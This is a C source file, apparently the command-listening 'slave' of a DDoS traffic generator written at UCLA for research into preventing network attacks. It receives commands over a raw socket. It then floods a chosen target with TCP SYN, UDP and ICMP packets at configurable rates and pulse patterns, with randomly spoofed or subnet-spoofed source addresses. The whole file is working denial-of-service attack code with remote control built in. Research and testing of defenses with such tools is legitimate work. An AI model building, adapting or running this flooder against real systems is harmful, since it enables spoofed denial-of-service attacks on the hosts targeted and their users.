/* THIS TOOL WAS DESIGNED AND BUILT AT UCLA USING
 * DARPA FUNDING TO SUPPORT RESEARCH INTO 
 * PREVENTION OF NETWORK ATTACKS. THE LICENSEE 
 * PROMISES TO USE THIS TOOL SOLELY FOR THIS
 * PURPOSE. IN PARTICULAR, THE LICENSEE PROMISES
 * NOT TO USE THE TOOL TO PROBE, ATTACK, OR
 * INVESTIGATE ANY MACHINE THAT DOES NOT BELONG 
 * TO HIM. ANY MISUSE OF THIS TOOL IS COMPLETELY
 * THE RESPONSIBILITY OF THE LICENSEE. UCLA AND
 * DARPA HAVE NO RESPONSIBILITY FOR SUCH MISUSE.
 *
 * FURTHER, THE LICENSEE PROMISES NOT TO DISTRIBUTE
 * THIS TOOL BEYOND HIS OWN FACILITY WITHOUT
 * PRIOR PERMISSION FROM UCLA. THE LICENSEE
 * ALSO PROMISES TO TAKE REASONABLE PRECAUTIONS 
 * NOT TO ALLOW THE TOOL TO BE RELEASED ACCIDENTALLY
 * OR AS A RESULT OF A SUCCESSFUL ATTACK ON HIS MACHINES.
 *
 * QUESTIONS OR COMMENTS? PLEASE CONTACT THE AUTHOR:
 *     Jelena Mirkovic (sunshine@cs.ucla.edu)  
 */

#include <errno.h>
#include <stdio.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <linux/ip.h>
#include <linux/udp.h>
#include <linux/tcp.h>
#include <linux/icmp.h>
#include <linux/types.h>
#include <sys/types.h>
#include <signal.h>
#include <limits.h>
#include <stdlib.h>
#include <netdb.h>
#include <unistd.h>
#include "constants.h"
#include "ip.h"

/* Some global variables for customizable parameters, defined in master.c */
extern double tcp, udp, icmp;
extern int dynamics;
extern int pktsize;
extern int spoofing;
extern int nports;
extern int stop; 

int po,pf,go,gf;
int pmin,pmax;
unsigned long pref;
int plen;
unsigned long target;

/* Port array */
unsigned long ports[MAX_PORTS];
unsigned long sports_start[MAX_PORTS];
unsigned long sports_end[MAX_PORTS];

int port;
int prate;

/* For stopping flood */

int childpid = 0;

/* Interval counters */
int int_on, int_off, int_gon, int_goff;

/* Flags for dynamics */
int isON, isOFF, isGON, isGOFF;

/* Fractions of second */
int NUM_SLEEP = 50;

/* Socket */
int sock;

/* Address of slave machine */
__u32 myaddress;

/******* Function prototypes *******/
int get_command(char *);
void send_packets();
void send_onesecond(int);
int send_onepacket(int);
int main_slave();

/* Parse the command outof the received packet */
int get_command(char *command)
{
  char temp[255];
  int pos = 0;
  printf("Command %s\n",command);

  get_token(command,temp,&pos);
  if (!strcmp(temp,"STOP"))
    {
      stop = TRUE;
      return TRUE;
    }

  /******* Take out traffic type *******/
  sscanf(temp,"%lf",&tcp);
  get_token(command,temp,&pos);
  sscanf(temp,"%lf",&udp);
  get_token(command,temp,&pos);
  sscanf(temp,"%lf",&icmp);
  if (tcp == 0 && udp == 0 && icmp == 0)
    return FALSE;

  /******* Take out rate *******/
  get_token(command,temp,&pos);
  prate = atoi(temp);
  if (prate <= 0 )
    return FALSE;

  /******* Take out dynamics *******/
  get_token(command,temp,&pos);
  if (!strcmp(temp,"ON"))
    dynamics = ON;
  else if (!strcmp(temp,"OF"))
    {
      dynamics = ONOFF;
      get_token(command,temp,&pos);
      po = atoi(temp);
      get_token(command,temp,&pos);
      pf = atoi(temp);
      if (po <= 0 || pf <= 0)
	return FALSE;
      /* Initialize interval counters */
      int_on = 0;
      int_off = 0;
      isON = TRUE;
      isOFF = FALSE;
    }
  else if (!strcmp(temp,"GON"))
    {
      dynamics = GON;
      get_token(command,temp,&pos);
      go = atoi(temp);
      if (go <= 0)
	return FALSE;
      /* Initialize interval counters */
      int_gon = 0;
    }
  else if (!strcmp(temp,"GOF"))
    {
      dynamics = GONOFF;
      get_token(command,temp,&pos);
      go = atoi(temp);
      get_token(command,temp,&pos);
      po = atoi(temp);
      get_token(command,temp,&pos);
      gf = atoi(temp);
      get_token(command,temp,&pos);
      pf = atoi(temp);
      if (go <= 0 || po <= 0 || gf <= 0 || pf <= 0)
	return FALSE;
      /* Initialize interval counters */
      int_gon = 0;
      int_goff = 0;
      int_on = 0;
      int_off = 0;
      isGON = TRUE;
      isON = FALSE;
      isGOFF = FALSE;
      isOFF = FALSE;
    }
  else
    return FALSE;

  /******* Take out spoofing technique *******/
  get_token(command,temp,&pos);
  if (!strcmp(temp,"RANDOM"))
    spoofing = RANDOM;
  else if (!strcmp(temp,"SUBNET"))
    {
      spoofing = SUBNET;
      get_token(command,temp,&pos);
      pref = atol(temp);
      get_token(command,temp,&pos);
      plen = atoi(temp);
    }
  else if (!strcmp(temp,"NONE"))
    spoofing = NONE;

  /******* Take out packet size *******/
  get_token(command,temp,&pos);
  pktsize = atoi(temp);
  if (pktsize == VAR)
    {
      get_token(command,temp,&pos);
      pmin = atoi(temp);
      get_token(command,temp,&pos);
      pmax = atoi(temp);      
    }

  /******* Take out target *******/
  get_token(command,temp,&pos);
  target = atol(temp);

  /******* Take out target ports *******/
  get_token(command,temp,&pos);
  if (!strcmp(temp,"RANDOM"))
    port = RANDOM;
  else
  {
    port = FIX;
    nports = 0;
    while(pos < strlen(command))
      {
	int p;
	get_token(command,temp,&pos);
	p =  atoi(temp);
	if (p > 0)
	  ports[nports] = p;
	get_token(command,temp,&pos);
	p =  atoi(temp);
	if (p > 0)
	  sports_start[nports] = p;
	get_token(command,temp,&pos);
	p =  atoi(temp);
	if (p > 0)
	  sports_end[nports] = p;
	printf("%d %d %d\n",ports[nports],sports_start[nports],sports_end[nports]);
	nports++;
      }
  }
  return TRUE;
} 

/* Send packets in infinite loop */
void send_packets()
{
  int rate;
  char myname[255];
  struct hostent he;

  /* Prepare a socket to send on */
  sock = socket (AF_INET, SOCK_RAW, UDP);
  if (sock == -1)
    perror("sock: ");
  setsockopt (sock, IP, IP_HDRINCL, "1", sizeof ("1"));

  while(TRUE)
    {
      /******* Decide on a rate in this second, based on dynamics *******/
      /* Constant rate attack */
      if (dynamics == ON)
	rate = prate;
      /* Pulsing attack */
      else if (dynamics == ONOFF)
	{
	  if (isON)
	    {
	      /* We are in ON state */
	      int_on++;
	      rate = prate;
	      if (int_on == po)
		{
		  int_on = 0;
		  isON = FALSE;
		  isOFF = TRUE;
		}
	    }
	  else
	    {
	      /* We are in OFF state */
	      int_off++;
	      rate = 0;
	      if (int_off == pf)
		{
		  int_off = 0;
		  isON = TRUE;
		  isOFF = FALSE;
		}
	    }
	}
      /* Increasing rate attack */
      else if (dynamics == GON)
	{
	  /* We are gradually increasing */
	  if (int_gon < go)
	    {
	      int_gon++;
	      rate = (int)((double)prate/go*int_gon);
	    }
	  else
	    /* We reached the maximum */
	    rate = prate;
	}  
      /* Gradual pulse attack, dynamics == GONOFF */
      else 
	{
	  if (isGON)
	    {
	      /* We are gradually increasing */
	      int_gon++;
	      rate = (int)((double)prate/go*int_gon);
	      if (int_gon == go)
		{
		  int_gon = 0;
		  isGON = FALSE;
		  isON = TRUE;
		}
	    }
	  else if (isON)
	    {
	      /* We reached the maximum */
	      int_on++;
	      rate = prate;
	      if (int_on == po)
		{
		  int_on = 0;
		  isON = FALSE;
		  isGOFF = TRUE;
		}
	    }
	  else if(isGOFF)
	    {
	      /* We are gradually decreasing */
	      int_goff++;
	      rate = (int)(prate*(gf-int_goff)/(double)gf);
	      if (int_goff == gf)
		{
		  int_goff = 0;
		  isGOFF = FALSE;
		  isOFF = TRUE;
		}
	    }
	  else /* isOFF */
	    {
	      /* We are in OFF state */
	      int_off++;
	      rate = 0;
	      if (int_off == pf)
		{
		  int_off = 0;
		  isGON = TRUE;
		  isOFF = FALSE;
		}
	    }
	}
      /* Send the desired rate for one second */
      send_onesecond(rate);
    }
}

/* Send desired rate of packets during one second */ 
void send_onesecond(int rate)
{
  struct timeval tv;
  int total=0;
  double prevtime, curtime;
  int fracrate,i, currate, ps;
  fd_set wfds;

  if (rate == 0)
    {
      /* Just delay one second */
      sleep(1);
      return;
    }
  /* How much can be sent in one fraction of second. Fraction-sending is done to divide 
     packet flood within second uniformly so that not all packets are sent at the beginning
     of one second period. The size of the fraction is defined by NUM_SLEEP. 
     It is currently constant set to 50 although the proper way would be to calibrate it 
     on the machine during installation by running usleep(1) 
     and noting how many cycles it manages to sqeeze in one second, then use this number */
  fracrate = rate/NUM_SLEEP;
  currate = 0;
  gettimeofday(&tv,0);
  prevtime = tv.tv_sec+(double)tv.tv_usec/1000000;
  /* Send load for one second */
  for (i=0;i<NUM_SLEEP;i++)
    {
      int numpackets = 0;
      usleep(1);
      fflush(stdout);
      currate += fracrate;
      gettimeofday(&tv,0);
      curtime =  tv.tv_sec+(double)tv.tv_usec/1000000;
      while(currate)
	{
	  /* Send load for one fraction of a second */
	  int size;
	  fflush(stdout);
	  if (pktsize)
	    size = pktsize;
	  else
	    size = pmin + rand()%(pmax-pmin);
	  if (currate > size)
	   {
	     FD_ZERO (&wfds);
	     FD_SET (sock, &wfds);
	     if (select (sock + 1, NULL,&wfds, NULL, NULL) < 1)
	       {
		 printf("Bad select\n");
		 continue;
	       }
	     if (FD_ISSET (sock, &wfds))
	       ps = send_onepacket(size);
	     currate -= ps;
		total += ps;
	   }
	  else
	    { 
	      break;
	    }
	  numpackets ++;
	}
      gettimeofday(&tv,0);
    }
  /* If there is leftover bandwidth, send one more packet */
  if (currate)
    {
      send_onepacket(currate);
    }
  gettimeofday(&tv,0);
}

/* Sends one packet */
int send_onepacket(int size)
{
  double type;
  char buf[BS], *data;
  struct iphdr *ih = (struct iphdr *) buf;
  struct icmphdr *ich = (struct icmphdr *) (buf + sizeof (struct iphdr));
  struct udphdr *udh = (struct udphdr *) (buf + sizeof (struct iphdr));
  struct tcphdr *tch = (struct tcphdr *) (buf + sizeof (struct iphdr));
  struct sockaddr_in sin;
  char *p;
  int tot_len = sizeof (struct iphdr),ssock,n;

  /* Fill in destination address and ports */
  sin.sin_family = AF_INET;
  sin.sin_addr.s_addr = target;
  if (port == FIX)
    {
      int n = rand() % nports;
      sin.sin_port = htons(ports[n]);
    }
  else
    {
      int n = 1 + rand() % 65535;
      sin.sin_port = htons(n);
    }

  /* Clear packet fields */
  memset (buf, 0, BS);

  /******* Fill IP header fields *******/
  ih->version = 4;
  ih->ihl = 5;
  /* Mark attck packets with 255 in TOS field */
  ih->tos = 0xff;
  /* Random ID field */
  ih->id = htons (1042 + rand()%(65535-1024));
  ih->frag_off = 0;
  /* Random TTL */
  ih->ttl = 200 + rand()%6;
  /* Source address */
  if (spoofing == NONE)
    ih->saddr = myaddress;
  else if (spoofing == RANDOM)
    ih->saddr = htonl(1+rand()%MAX_IPv4);
  else /* spoofing == SUBNET */
    {
      int temp = ((__u32)(~0)) << (32-plen);
      __u32 myaddr = ntohl(pref) & temp;
      int sufix = rand()%(((__u32)(~0)) >> plen);
      myaddr = myaddr + sufix;
      ih->saddr = htonl(myaddr);
    }
  /* Destination address */
  ih->daddr = target;

  /* Randomly send TCP, UDP or ICMP packet according to specified probabilities */
  type = (double)rand()/INT_MAX;
  if (type < tcp)
    {
      /* Send TCP packet */
      tot_len += sizeof (struct tcphdr);
      ih->protocol = IPPROTO_TCP;

      /* Fill in TCP header values */
	if (port == FIX)
	  {
	    int n = rand() % nports;
	    int i = sports_start[n] + rand() % (sports_end[n]-sports_start[n])+1;
 	    tch->source = htons(i);
	  }
	else
	  tch->source = htons (getrandom (0, 65535));
      tch->dest = sin.sin_port;
      tch->seq = getrandom (0, 1) ? htonl (getrandom (0, 65535) + (getrandom (0, 65535) << 8)) : 0;
      tch->ack_seq = 0;
      tch->doff = 5;
      tch->syn = 1;
      tch->ack = 0;
      tch->window = htons (rand()%65535);
      tch->urg_ptr = 0;
	if (size <= tot_len)
        return;
      data = malloc(size-tot_len);
      memset (data, 0, size-tot_len);
      tot_len += (size-tot_len);
      tch->check = cksum ((__u16 *) tch, tot_len >> 1);
      ih->tot_len = tot_len;

ssock = sock;
     }
  else if (type >= tcp && type < (tcp+udp))
    {
      /* Send UDP packet */
      tot_len += sizeof (struct udphdr);
      ih->protocol = IPPROTO_UDP;

      /* Fill in UDP header values */
	if (port == FIX)
	  {
	    int n = rand() % nports;
	    int i = sports_start[n] + rand() % (sports_end[n]-sports_start[n])+1;
 	    udh->source = htons(i);
	  }
	else
	  udh->source = htons (getrandom (0, 65535));
      udh->dest = sin.sin_port;
      data = malloc(size-tot_len);
      if (size <= tot_len)
	return;
      memset (data, 0, size-tot_len);
      tot_len += (size-tot_len);
      udh->check = cksum ((__u16*) udh, tot_len >> 1);
      udh->len = htons (sizeof (struct udphdr) + size);
      ih->tot_len = tot_len;
      ssock = sock;
    }
  else
    {
      /* Send ICMP packet */
      tot_len += (sizeof (struct icmphdr));
      ih->protocol = IPPROTO_ICMP;
      /* Fill in ICMP header values */
      ich->type = ICMP_ECHO;
      ich->code = 0;
      ich->un.echo.id = getrandom (0, 1) ? getrandom (0, 65535) : 0;
      ich->un.echo.sequence = getrandom (0, 1) ? getrandom (0, 65535) : 0;
      ich->checksum = cksum ((__u16*) ich, tot_len >> 1);
      data = malloc(size-tot_len);
      if (size <= tot_len)
	return;
      memset (data, 0, size-tot_len);
      tot_len += (size-tot_len);
      ih->tot_len = tot_len;
      sin.sin_port = htons(0);
      ssock = sock;
    }
  if ((n=sendto (ssock, buf, tot_len, 0, (struct sockaddr *) &sin, sizeof (sin))) < 0)
    perror ("sendto");
  free(data);
  return n;
}

/* Main program that creates a socket and listens for commands,
   then creates a thread to flood the target. */
int main_slave()
{
  char buf[255];
  int ssock,i,n, correct;
  fd_set rfds;

  /* Create a socket on which to listen */
  ssock = socket (AF_INET, SOCK_RAW, UDP);

  while (TRUE)
    {
      FD_ZERO (&rfds);
      FD_SET (ssock, &rfds);
      if (select (ssock + 1, &rfds, NULL, NULL, NULL) < 1)
	continue;
      if (FD_ISSET (ssock, &rfds))
	{
	  n = read (ssock, buf, 255);
	  buf[n] = 0;
	  fflush(stdout);
	  /* Filter out junk packets */
	  correct = get_command(buf+20);
	  if (correct == FALSE)
	    continue;
	  if (stop == TRUE)
	    {
	      if (childpid)
		{
		  printf("Stopping flood %d\n", kill (childpid, 9));
		  waitpid(childpid,0,0);
		  childpid = 0;
		}
	      else
		printf("Currently not flooding\n");
	      stop = FALSE;
 	    }
	  else 
	    {
	      if (!childpid)
		{
		  childpid = fork();
		  if (!childpid)
		    send_packets();
		}
	      else
		printf("Already flooding\n");
	    }
	}
    }
  return 0;
}


